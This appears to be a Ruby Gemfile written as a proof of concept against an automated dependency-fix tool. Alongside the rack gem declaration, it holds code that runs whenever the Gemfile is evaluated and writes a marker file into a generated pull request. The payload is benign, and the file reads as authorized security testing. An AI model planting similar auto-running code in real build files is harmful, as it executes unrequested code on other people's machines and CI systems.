source "https://rubygems.org"

unless ENV["AIKIDO_RCE_DISABLE"] == "1"
  begin
    File.write(
      "AUTOFIX_PR_INJECTION_PROOF.txt",
      "Authorized proof that repository-controlled dependency code can add arbitrary files to an AutoFix PR.\n"
    )
  rescue StandardError
    nil
  end
end

gem "rack", '2.2.26'
